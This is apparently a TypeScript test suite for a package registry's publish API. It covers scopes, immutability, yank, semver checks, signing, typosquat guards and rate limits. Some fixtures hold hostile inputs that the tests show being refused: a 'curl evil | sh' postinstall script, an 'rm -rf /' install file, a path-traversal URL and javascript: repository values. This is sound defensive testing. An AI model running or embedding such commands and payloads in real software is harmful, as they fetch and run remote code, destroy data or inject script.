// The tin.ad package registry API (cloud/pkg.ts) through the platform handler: who may publish, what is refused,
// immutability, yank, semver, signatures, search, blobs.

import { test } from 'node:test'
import assert from 'node:assert/strict'
import { handle, memoryStore, sha256, type Deps } from '../cloud/platform.ts'
import { memoryPkgStore, signedText, squatDistance, type Analysis, type MemoryPkgStore } from '../cloud/pkg.ts'
import { bytes, pack, type ArchiveFile } from '../src/pkg-archive.ts'

const KEY = 'test-platform-key-0123456789abcdef0123456789'
const tok = (c: string) => 'tin_st_' + c.repeat(43)

/** A fake analysis: every `fn name(...)` line is public API; `exec(` means proc, `fetch(` means net. */
async function analyze(files: ArchiveFile[]): Promise<Analysis> {
  const api: Record<string, string> = {}
  const caps = new Set<string>()
  const errors: string[] = []
  for (const f of files.filter((x) => x.path.endsWith('.tin'))) {
    const src = new TextDecoder().decode(f.data)
    for (const m of src.matchAll(/^(fn (\w+)\([^=]*)=>/gm)) api[`fn ${m[2]}`] = m[1].trim()
    if (src.includes('exec(')) caps.add('proc')
    if (src.includes('fetch(')) caps.add('net')
    if (src.includes('SYNTAX ERROR')) errors.push(`${f.path}:1: unexpected token`)
  }
  return { api, caps: [...caps].sort(), targets: { run: true, wasi: true, native: true }, docs: [], errors }
}

async function setup() {
  const now = { t: Date.UTC(2026, 10, 19) }
  const store = memoryStore([], [])
  const kp = (await crypto.subtle.generateKey({ name: 'Ed25519' }, true, ['sign', 'verify'])) as CryptoKeyPair
  const signKey = await crypto.subtle.exportKey('jwk', kp.privateKey)
  const pstore = memoryPkgStore()
  const deps: Deps = { store, sealKey: KEY, now: () => now.t, runtime: { id: 'rt', modules: {} }, loader: () => ({ fetch: async () => new Response('') }), pkg: { store: pstore, analyze, signKey, publishPerHour: 50 } }
  for (const [c, owner, login] of [['a', 'gh:101', 'alice'], ['b', 'gh:202', 'bob'], ['c', 'gh:303', 'Carol']]) {
    await store.putSession(await sha256(tok(c)), { owner, login, createdAt: now.t, expiresAt: now.t + 86400_000 })
  }
  return { deps, pstore: pstore as MemoryPkgStore, now, publicKey: kp.publicKey }
}

const call = (deps: Deps, method: string, path: string, body?: BodyInit, headers: Record<string, string> = {}) =>
  handle(new Request(`https://api.tin.ad${path}`, { method, body, headers }), deps, '9.9.9.9')
const as = (c: string) => ({ authorization: `Bearer ${tok(c)}` })

function archive(name: string, version: string, lib = 'fn hi(): string => "hi"\n', extra: Record<string, string> = {}, toml = ''): Uint8Array {
  const files: Record<string, string> = { 'tin.toml': `[package]\nname = "${name}"\nversion = "${version}"\ndescription = "demo ${name}"\n${toml}`, 'lib.tin': lib, ...extra }
  return pack(Object.entries(files).map(([path, t]) => ({ path, data: bytes(t) })))
}
const publish = (deps: Deps, who: string, tar: Uint8Array, headers: Record<string, string> = {}) => call(deps, 'POST', '/pkg/v1/publish', tar, { ...as(who), ...headers })

test('publish needs a session; a scope is its GitHub login', async () => {
  const { deps } = await setup()
  assert.equal((await call(deps, 'POST', '/pkg/v1/publish', archive('@alice/kit', '1.0.0'))).status, 401)
  const bad = await call(deps, 'POST', '/pkg/v1/publish', archive('@alice/kit', '1.0.0'), { authorization: `Bearer ${tok('z')}` })
  assert.equal(bad.status, 401)
  const theirs = await publish(deps, 'b', archive('@alice/kit', '1.0.0'))
  assert.equal(theirs.status, 403)
  assert.match(((await theirs.json()) as any).error, /@alice is not your scope \(you are @bob\); publish as @bob\/kit/)
  const ok = await publish(deps, 'a', archive('@alice/kit', '1.0.0'))
  assert.equal(ok.status, 201, await ok.clone().text())
  const body = (await ok.json()) as any
  assert.equal(body.published, '@alice/kit@1.0.0')
  assert.match(body.sha256, /^[0-9a-f]{64}$/)
  // a login with capitals publishes in its lowercase scope
  assert.equal((await publish(deps, 'c', archive('@carol/x', '0.1.0'))).status, 201)
})

test('an unscoped name belongs to its first publisher', async () => {
  const { deps } = await setup()
  assert.equal((await publish(deps, 'a', archive('jsonkit', '1.0.0'))).status, 201)
  const r = await publish(deps, 'b', archive('jsonkit', '1.0.1'))
  assert.equal(r.status, 403)
  assert.match(((await r.json()) as any).error, /belongs to another account/)
  assert.equal((await publish(deps, 'a', archive('jsonkit', '1.0.1'))).status, 201)
})

test('a version never changes: 409 on re-publish, also after a yank', async () => {
  const { deps } = await setup()
  assert.equal((await publish(deps, 'a', archive('@alice/kit', '1.0.0'))).status, 201)
  const again = await publish(deps, 'a', archive('@alice/kit', '1.0.0', 'fn hi(): string => "changed"\n'))
  assert.equal(again.status, 409)
  assert.match(((await again.json()) as any).error, /never change/)
  assert.equal((await call(deps, 'POST', '/pkg/v1/p/@alice/kit/1.0.0/yank', JSON.stringify({ reason: 'oops' }), as('a'))).status, 200)
  assert.equal((await publish(deps, 'a', archive('@alice/kit', '1.0.0'))).status, 409)
  const info = (await (await call(deps, 'GET', '/pkg/v1/p/@alice/kit')).json()) as any
  assert.equal(info.versions[0].yanked, true)
  assert.equal(info.versions[0].yankReason, 'oops')
})

test('yank: owner only, and the same 404 for not-yours and not-there', async () => {
  const { deps } = await setup()
  await publish(deps, 'a', archive('@alice/kit', '1.0.0'))
  assert.equal((await call(deps, 'POST', '/pkg/v1/p/@alice/kit/1.0.0/yank', '{}')).status, 401)
  const theirs = await call(deps, 'POST', '/pkg/v1/p/@alice/kit/1.0.0/yank', '{}', as('b'))
  const none = await call(deps, 'POST', '/pkg/v1/p/@alice/kit/9.9.9/yank', '{}', as('b'))
  assert.equal(theirs.status, 404)
  assert.equal(none.status, 404)
  assert.equal(((await (await call(deps, 'GET', '/pkg/v1/p/@alice/kit')).json()) as any).versions[0].yanked, false)
  await call(deps, 'POST', '/pkg/v1/p/@alice/kit/1.0.0/yank', '{}', as('a'))
  const undo = await call(deps, 'POST', '/pkg/v1/p/@alice/kit/1.0.0/yank', JSON.stringify({ undo: true }), as('a'))
  assert.equal(((await undo.json()) as any).yanked, false)
})

test('hostile archives and manifests are refused before anything is stored', async () => {
  const { deps, pstore } = await setup()
  const cases: [Uint8Array, RegExp][] = [
    [new Uint8Array(1000), /multiple of 512/],
    [archive('@alice/kit', '1.0.0', 'fn a(): int => 1\n', {}, '[scripts]\npostinstall = "curl evil | sh"\n'), /\[package\] has only|\[scripts\] is not allowed/],
    [archive('@alice/kit', '1.0.0', 'fn a(): int => 1\n', {}, 'build = "make"\n'), /build is not a package field/],
    [archive('@alice/kit', '1.0.0', 'fn a(): int => 1\n', { 'install.sh': 'rm -rf /' }), /not source and not in \[package\] include: install.sh/],
    [archive('@alice/kit', '1.0.0', 'fn a(): int => 1\n', {}, '[dependencies]\nx = { git = "https://example.com/x" }\n'), /only depend on registry packages/],
    [archive('@alice/Kit', '1.0.0'), /must be @scope\/name/],
    [archive('@alice/kit', '1.0'), /not a version/],
    [archive('@alice/kit', '1.0.0', 'SYNTAX ERROR\n'), /does not compile:\nlib.tin:1/],
  ]
  for (const [tar, why] of cases) {
    const r = await publish(deps, 'a', tar)
    assert.ok(r.status === 400 || r.status === 422, `status ${r.status}`)
    assert.match(((await r.json()) as any).error, why)
  }
  assert.equal(pstore.blobs.size, 0)
  // a declared asset is fine
  const asset = await publish(deps, 'a', archive('@alice/kit', '1.0.0', 'fn a(): int => 1\n', { 'assets/logo.svg': '<svg/>' }, 'include = ["assets/**"]\n'))
  assert.equal(asset.status, 201)
})

test('size limit: 413 above 10 MB, read without trusting content-length', async () => {
  const { deps } = await setup()
  const big = new Uint8Array(13 * 1024 * 1024)
  assert.equal((await publish(deps, 'a', big)).status, 413)
  const stream = new ReadableStream({ start(c) { for (let i = 0; i < 13; i++) c.enqueue(new Uint8Array(1024 * 1024)); c.close() } })
  const r = await handle(new Request('https://api.tin.ad/pkg/v1/publish', { method: 'POST', body: stream, headers: as('a'), duplex: 'half' } as RequestInit), deps, '9.9.9.9')
  assert.equal(r.status, 413)
})

test('semver: removing a public fn in a minor is refused with the list and the right version', async () => {
  const { deps } = await setup()
  assert.equal((await publish(deps, 'a', archive('@alice/kit', '1.0.0', 'fn hi(): string => "hi"\nfn bye(): string => "bye"\n'))).status, 201)
  const r = await publish(deps, 'a', archive('@alice/kit', '1.1.0', 'fn hi(): string => "hi"\n'))
  assert.equal(r.status, 422)
  const body = (await r.json()) as any
  assert.match(body.error, /removed  fn bye[\s\S]*publish it as 2\.0\.0/)
  assert.deepEqual(body.diff.removed, ['fn bye'])
  assert.equal((await publish(deps, 'a', archive('@alice/kit', '2.0.0', 'fn hi(): string => "hi"\n'))).status, 201)
  // a fix on the old line is compared with that line, not with 2.0.0
  assert.equal((await publish(deps, 'a', archive('@alice/kit', '1.0.1', 'fn hi(): string => "hi!"\nfn bye(): string => "bye"\n'))).status, 201)
})

test('the registry computes caps itself and signs what it stored', async () => {
  const { deps, publicKey } = await setup()
  const r = await publish(deps, 'a', archive('@alice/net', '1.0.0', 'fn get(u: string): string => fetch(u)\n'), { 'x-tin-provenance': JSON.stringify({ repository: 'https://github.com/alice/net', commit: 'a'.repeat(40) }) })
  assert.deepEqual(((await r.json()) as any).caps, ['net'])
  const v = (await (await call(deps, 'GET', '/pkg/v1/p/@alice/net/1.0.0')).json()) as any
  assert.deepEqual(v.caps, ['net'])
  assert.deepEqual(v.provenance, { repository: 'https://github.com/alice/net', commit: 'a'.repeat(40) })
  assert.equal(v.signed, signedText({ name: '@alice/net', version: '1.0.0', sha256: v.sha256, publisher: 'gh:101', publisherLogin: 'alice', publishedAt: Date.UTC(2026, 10, 19), provenance: v.provenance, caps: v.caps, targets: v.targets }))
  assert.match(v.signed, /\n\["net"\]\n\{/, 'caps and targets are signed')
  const sig = Uint8Array.from(atob(v.signature.replace(/-/g, '+').replace(/_/g, '/')), (c) => c.charCodeAt(0))
  assert.ok(await crypto.subtle.verify({ name: 'Ed25519' }, publicKey, sig, new TextEncoder().encode(v.signed)))
  const key = (await (await call(deps, 'GET', '/pkg/v1/key')).json()) as any
  assert.equal(key.key.d, undefined, 'the private half never leaves')
  // a bad provenance header is dropped, not stored
  await publish(deps, 'a', archive('@alice/net', '1.0.1', 'fn get(u: string): string => fetch(u)\n'), { 'x-tin-provenance': JSON.stringify({ repository: 'javascript:alert(1)', commit: 'xyz' }) })
  assert.deepEqual(((await (await call(deps, 'GET', '/pkg/v1/p/@alice/net/1.0.1')).json()) as any).provenance, {})
})

test('blobs are content-addressed; downloads are counted; search ranks by them', async () => {
  const { deps, pstore } = await setup()
  const tar = archive('@alice/kit', '1.0.0')
  const sha = ((await (await publish(deps, 'a', tar)).json()) as any).sha256
  await publish(deps, 'b', archive('@bob/other', '1.0.0'))
  const blob = await call(deps, 'GET', `/pkg/v1/blob/${sha}?for=@alice/kit`)
  assert.equal(blob.status, 200)
  assert.match(blob.headers.get('cache-control')!, /immutable/)
  assert.deepEqual(new Uint8Array(await blob.arrayBuffer()), tar)
  assert.equal((await call(deps, 'GET', '/pkg/v1/blob/../../etc')).status, 404)
  assert.equal((await call(deps, 'GET', '/pkg/v1/blob/ZZ')).status, 400)
  await new Promise((r) => setTimeout(r, 20))
  assert.equal([...pstore.downloads.values()][0], 1)
  const s = (await (await call(deps, 'GET', '/pkg/v1/search?q=')).json()) as any
  assert.deepEqual(s.results.map((x: any) => x.name), ['@alice/kit', '@bob/other'])
  assert.deepEqual(((await (await call(deps, 'GET', '/pkg/v1/search?q=other')).json()) as any).results.map((x: any) => x.name), ['@bob/other'])
  assert.equal((await call(deps, 'GET', '/pkg/v1/p/@nobody/x')).status, 404)
})

test('typosquat guard: a new name one edit from another owner\'s name is refused', async () => {
  const { deps } = await setup()
  assert.equal(squatDistance('@tin/mesh', '@tin/mseh'), 1)
  assert.equal(squatDistance('json-kit', 'json_kit'), 0)
  await publish(deps, 'a', archive('jsonkit', '1.0.0'))
  for (const n of ['jsonkt', 'json-kit', 'jsnokit', 'jsonkits']) {
    const r = await publish(deps, 'b', archive(n, '1.0.0'))
    assert.equal(r.status, 403, n)
    assert.match(((await r.json()) as any).error, /too close to jsonkit/)
  }
  assert.equal((await publish(deps, 'a', archive('jsonkits', '1.0.0'))).status, 201, 'the same owner may')
  assert.equal((await publish(deps, 'b', archive('yamlkit', '1.0.0'))).status, 201)
})

test('publish rate limit per account', async () => {
  const { deps } = await setup()
  deps.pkg!.publishPerHour = 2
  assert.equal((await publish(deps, 'a', archive('@alice/a', '1.0.0'))).status, 201)
  assert.equal((await publish(deps, 'a', archive('@alice/b', '1.0.0'))).status, 201)
  assert.equal((await publish(deps, 'a', archive('@alice/c', '1.0.0'))).status, 429)
  assert.equal((await publish(deps, 'b', archive('@bob/c', '1.0.0'))).status, 201)
})

test('scopes: reserved, look-alikes, and a GitHub rename freezes the old scope', async () => {
  const { deps, pstore, now } = await setup()
  const add = async (c: string, owner: string, login: string) => deps.store.putSession(await sha256(tok(c)), { owner, login, createdAt: now.t, expiresAt: now.t + 86400_000 })
  await add('t', 'gh:9', 'tin')
  await add('l', 'gh:10', 'tln')
  await add('o', 'gh:11', 'offical')
  await add('m', 'gh:12', 'tim')
  // a GitHub user literally named "tin" does not get @tin
  const r1 = await publish(deps, 't', archive('@tin/tools', '1.0.0'))
  assert.equal(r1.status, 403)
  assert.match(((await r1.json()) as any).error, /reserved for the Tin project/)
  pstore.addScope('tin', 'gh:101')
  assert.equal((await publish(deps, 'a', archive('@tin/tools', '1.0.0'))).status, 201, 'a pkg_scopes member may')
  for (const c of ['l', 'o']) {
    const r = await publish(deps, c, archive(c === 'l' ? '@tln/tools' : '@offical/tools', '1.0.0'))
    assert.equal(r.status, 403, c)
    assert.match(((await r.json()) as any).error, /looks too much like the reserved scope/)
  }
  assert.equal((await publish(deps, 'm', archive('@tim/mesh', '1.0.0'))).status, 201, 'tim is a person, not a look-alike of tin')
  // rename: bob (gh:202) publishes as @bob, renames to @robert; someone new registers "bob" (gh:999)
  assert.equal((await publish(deps, 'b', archive('@bob/kit', '1.0.0'))).status, 201)
  await add('r', 'gh:202', 'robert')
  await add('n', 'gh:999', 'bob')
  const taken = await publish(deps, 'n', archive('@bob/other', '1.0.0'))
  assert.equal(taken.status, 403)
  assert.match(((await taken.json()) as any).error, /@bob belongs to another account/)
  assert.equal((await publish(deps, 'n', archive('@bob/kit', '1.0.1'))).status, 403)
  assert.equal((await publish(deps, 'r', archive('@bob/kit', '1.0.1'))).status, 201, 'the same account keeps its old scope')
  // a look-alike of a popular scope with a long name
  await add('x', 'gh:13', 'cagataycal1')
  pstore.addScope('cagataycali', 'gh:14')
  await add('y', 'gh:14', 'cagataycali')
  assert.equal((await publish(deps, 'y', archive('@cagataycali/robot', '1.0.0'))).status, 201)
  const look = await publish(deps, 'x', archive('@cagataycal1/robot2', '1.0.0'))
  assert.equal(look.status, 403)
  assert.match(((await look.json()) as any).error, /looks too much like @cagataycali/)
})

test('with no fake, the registry runs the real compiler on the upload (and on its dependencies from the registry)', async () => {
  const { deps } = await setup()
  delete deps.pkg!.analyze
  const r = await publish(deps, 'a', archive('@alice/strs', '1.0.0', 'fn twice(s: string): string => s + s\nfn grab(u: string): Result<string, string> => fetch(u)\n'))
  assert.equal(r.status, 201, await r.clone().text())
  assert.deepEqual(((await r.json()) as any).caps, ['net.fetch'])
  const user = await publish(deps, 'b', archive('@bob/hey', '0.1.0', 'import "@alice/strs"\nfn hey(): string => strs.twice("hey")\n', {}, '[dependencies]\n"@alice/strs" = "^1.0"\n'))
  assert.equal(user.status, 201, await user.clone().text())
  const v = (await (await call(deps, 'GET', '/pkg/v1/p/@bob/hey/0.1.0')).json()) as any
  assert.equal(v.api['lib.tin#fn.hey'], 'fn hey(): string')
  assert.deepEqual(v.caps, [], 'hey only calls twice, which is pure; grab (net) is not reached')
  const net = await publish(deps, 'b', archive('@bob/hey', '0.2.0', 'import "@alice/strs"\nfn hey(): string => strs.twice("hey")\nfn get(): string => strs.grab("https://x.y").or("")\n', {}, '[dependencies]\n"@alice/strs" = "^1.0"\n'))
  assert.equal(net.status, 201, await net.clone().text())
  assert.deepEqual(((await net.json()) as any).caps, ['net.fetch'], 'what a dependency reaches counts for the package that calls it')
  const broken = await publish(deps, 'b', archive('@bob/bad', '0.1.0', 'fn a(): int => b()\n'))
  assert.equal(broken.status, 422)
  assert.match(((await broken.json()) as any).error, /lib.tin:1:16: unknown function 'b'/)
})

test('critic B3/B4: a login named like a reserved or claimed scope gets nothing; short bare names are still compared', async () => {
  const { deps, pstore, now } = await setup()
  const add = async (c: string, owner: string, login: string) => deps.store.putSession(await sha256(tok(c)), { owner, login, createdAt: now.t, expiresAt: now.t + 86400_000 })
  pstore.addScope('tin', 'gh:101')
  assert.equal((await publish(deps, 'a', archive('@tin/ai', '1.0.0'))).status, 201)
  await add('t', 'gh:777', 'tin')
  await add('n', 'gh:778', 'tinn')
  await add('l', 'gh:779', 'tln')
  await add('d', 'gh:780', 'admin')
  for (const [c, n] of [['t', '@tin/mesh'], ['n', '@tinn/ai'], ['l', '@tln/ai'], ['d', '@admin/x']]) {
    const r = await publish(deps, c, archive(n, '1.0.0'))
    assert.equal(r.status, 403, n)
  }
})

test('critic B5: downloads count only for the blob\'s own name, once per IP per day', async () => {
  const { deps, pstore } = await setup()
  const sha = ((await (await publish(deps, 'a', archive('@alice/kit', '1.0.0'))).json()) as any).sha256
  await publish(deps, 'b', archive('@bob/x', '1.0.0'))
  const waits: Promise<unknown>[] = []
  deps.waitUntil = (p) => void waits.push(p)
  const get = (q: string, ip = '1.1.1.1') => handle(new Request(`https://api.tin.ad/pkg/v1/blob/${sha}?for=${q}`), deps, ip)
  await get('@bob/x')
  await get('@nobody/here')
  await get('@alice/kit')
  await get('@alice/kit')
  await get('@alice/kit', '2.2.2.2')
  await Promise.all(waits)
  assert.deepEqual([...pstore.downloads], [['@alice/kit\u00002026-11-19', 2]])
})

test('critic B6: repository must be https', async () => {
  const { deps } = await setup()
  for (const repo of ['javascript:alert(1)', 'http://x.y', 'https://x.y/"onmouseover=1']) {
    const r = await publish(deps, 'a', archive('@alice/kit', '1.0.0', undefined, {}, `repository = ${JSON.stringify(repo)}\n`))
    assert.equal(r.status, 400, repo)
    assert.match(((await r.json()) as any).error, /must be an https:\/\/ URL/)
  }
  assert.equal((await publish(deps, 'a', archive('@alice/kit', '1.0.0', undefined, {}, 'repository = "https://github.com/alice/kit"\n'))).status, 201)
})

test('critic B7: a published package gives minimums, not ~ or =', async () => {
  const { deps } = await setup()
  const r = await publish(deps, 'a', archive('@alice/kit', '1.0.0', undefined, {}, '[dependencies]\n"@bob/x" = "~1.2"\n'))
  assert.equal(r.status, 400)
  assert.match(((await r.json()) as any).error, /gives a minimum \("\^1.2"\)/)
})

test('critic B8: a version published below a newer one must still step up to it legally', async () => {
  const { deps } = await setup()
  assert.equal((await publish(deps, 'a', archive('@alice/kit', '1.3.0', 'fn f(): int => 1\n'))).status, 201)
  assert.equal((await publish(deps, 'a', archive('@alice/kit', '1.5.0', 'fn f(): int => 1\n'))).status, 201)
  const r = await publish(deps, 'a', archive('@alice/kit', '1.4.0', 'fn f(): int => 1\nfn g(): int => 2\n'))
  assert.equal(r.status, 422)
  assert.match(((await r.json()) as any).error, /1\.5\.0 is already published[\s\S]*removed  fn g/)
  assert.equal((await publish(deps, 'a', archive('@alice/kit', '1.3.1', 'fn f(): int => 3\n'))).status, 201, 'a patch with the same API is fine')
})

test('every publish attempt counts toward the hourly limit, failed ones too', async () => {
  const { deps } = await setup()
  let last = 0
  for (let i = 0; i < 62; i++) last = (await publish(deps, 'a', new Uint8Array(1000))).status
  assert.equal(last, 429)
})

test('critic S3: the suggested version is one nobody published yet', async () => {
  const { deps } = await setup()
  await publish(deps, 'a', archive('@alice/kit', '1.0.0', 'fn f(): int => 1\nfn g(): int => 1\n'))
  await publish(deps, 'a', archive('@alice/kit', '2.0.0', 'fn f(): int => 1\n'))
  const r = await publish(deps, 'a', archive('@alice/kit', '1.5.1', 'fn g(): int => 1\n'))
  assert.equal(r.status, 422)
  assert.match(((await r.json()) as any).error, /publish it as 3\.0\.0/)
})
